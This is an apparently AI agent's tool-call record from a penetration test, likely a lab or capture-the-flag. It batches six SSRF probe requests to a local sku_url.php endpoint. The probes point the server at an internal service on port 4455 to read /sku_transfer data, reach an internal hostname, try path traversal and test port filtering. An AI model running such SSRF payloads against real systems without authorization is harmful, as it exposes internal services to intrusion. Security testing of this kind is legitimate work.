# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_params_group":[{"identifier":"ssrf_root","params":{"form":{"url":"http://127.0.0.1:4455/"},"method":"POST","save-packet":true,"timeout":20,"url":"http://127.0.0.1:8081/sku_url.php"},"reason":"SSRF 根路径基线：后端自述文档","tool_name":"do_http_request"},{"identifier":"ssrf_transfer","params":{"form":{"url":"http://127.0.0.1:4455/sku_transfer"},"method":"POST","save-packet":true,"timeout":20,"url":"http://127.0.0.1:8081/sku_url.php"},"reason":"SSRF 读取 /sku_transfer 数据","tool_name":"do_http_request"},{"identifier":"ssrf_query_param","params":{"form":{"url":"http://127.0.0.1:4455/sku_transfer?sku=TRF999"},"method":"POST","timeout":20,"url":"http://127.0.0.1:8081/sku_url.php"},"reason":"查询参数传递对照","tool_name":"do_http_request"},{"identifier":"ssrf_hostname","params":{"form":{"url":"http://skumodel:4455/sku_validation"},"method":"POST","timeout":20,"url":"http://127.0.0.1:8081/sku_url.php"},"reason":"内部主机名直访对照，验证 host 固定行为","tool_name":"do_http_request"},{"identifier":"ssrf_traversal","params":{"form":{"url":"http://127.0.0.1:4455/sku_transfer/../sku_validation"},"method":"POST","timeout":20,"url":"http://127.0.0.1:8081/sku_url.php"},"reason":"路径穿越行为对照","tool_name":"do_http_request"},{"identifier":"ssrf_port_reject","params":{"form":{"url":"http://127.0.0.1:80/"},"method":"POST","timeout":20,"url":"http://127.0.0.1:8081/sku_url.php"},"reason":"非 4455 端口拒绝对照","tool_name":"do_http_request"}]}
```

